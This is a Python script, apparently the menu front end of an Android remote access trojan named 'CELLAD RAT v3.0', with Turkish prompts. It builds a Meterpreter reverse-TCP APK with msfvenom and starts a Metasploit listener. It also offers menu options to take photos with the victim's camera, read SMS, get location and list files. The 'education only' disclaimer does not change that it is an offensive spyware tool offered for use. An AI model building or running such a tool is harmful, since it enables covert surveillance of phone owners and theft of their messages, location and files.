#!/usr/bin/env python3
import os
import sys
from colorama import init, Fore, Style

CELLAD_BANNER = f"""
{Fore.RED}
  ██████  ███████ ██      ██      █████  ██████  
 ██      ██      ██      ██     ██   ██ ██   ██ 
 ██      █████   ██      ██     ███████ ██   ██ 
 ██      ██      ██      ██     ██   ██ ██   ██ 
  ██████ ███████ ███████ ███████ ██   ██ ██████  
                                                
 ██████  █████  ████████                         
 ██      ██   ██    ██                          
 ██      ███████    ██                          
 ██      ██   ██    ██                          
  ██████ ██   ██    ██                          
{Fore.YELLOW}
          CELLAD RAT v3.0 - Developer: ADAL
          Warning: Sadece eğitim içindir!
{Style.RESET_ALL}
"""

def main():
    init(autoreset=True)
    os.system('clear')
    print(CELLAD_BANNER)
    
    while True:
        print(f"{Fore.CYAN}[1] Payload Üret (APK)")
        print(f"[2] Listener Başlat")
        print(f"[3] Kamera (Fotoğraf Çek)")
        print(f"[4] SMS Oku")
        print(f"[5] Konum Al")
        print(f"[6] Dosya Listele")
        print(f"[0] Çıkış{Style.RESET_ALL}")
        
        secim = input(f"{Fore.GREEN}[>] Seçim: {Style.RESET_ALL}")
        
        if secim == '1':
            print(f"{Fore.GREEN}[+] APK üretiliyor...{Style.RESET_ALL}")
            os.system('msfvenom -p android/meterpreter/reverse_tcp LHOST=0.0.0.0 LPORT=4444 -o payloads/CELLAD.apk')
        elif secim == '2':
            print(f"{Fore.GREEN}[+] Listener başlatılıyor...{Style.RESET_ALL}")
            os.system('msfconsole -q -x "use exploit/multi/handler; set payload android/meterpreter/reverse_tcp; set LHOST 0.0.0.0; set LPORT 4444; exploit"')
        elif secim == '3':
            from modules.camera import CameraModule
            CameraModule().run()
        elif secim == '4':
            from modules.sms import SMSModule
            SMSModule().run()
        elif secim == '5':
            from modules.location import LocationModule
            LocationModule().run()
        elif secim == '6':
            from modules.files import FileModule
            FileModule().run()
        elif secim == '0':
            print(f"{Fore.RED}[+] Siktir git! Hoşçakal ADAL!{Style.RESET_ALL}")
            sys.exit(0)
        else:
            print(f"{Fore.RED}[!] 0-6 arası seç amk!{Style.RESET_ALL}")
        
        input(f"{Fore.YELLOW}[+] Devam için Enter...{Style.RESET_ALL}")

if __name__ == "__main__":
    main()
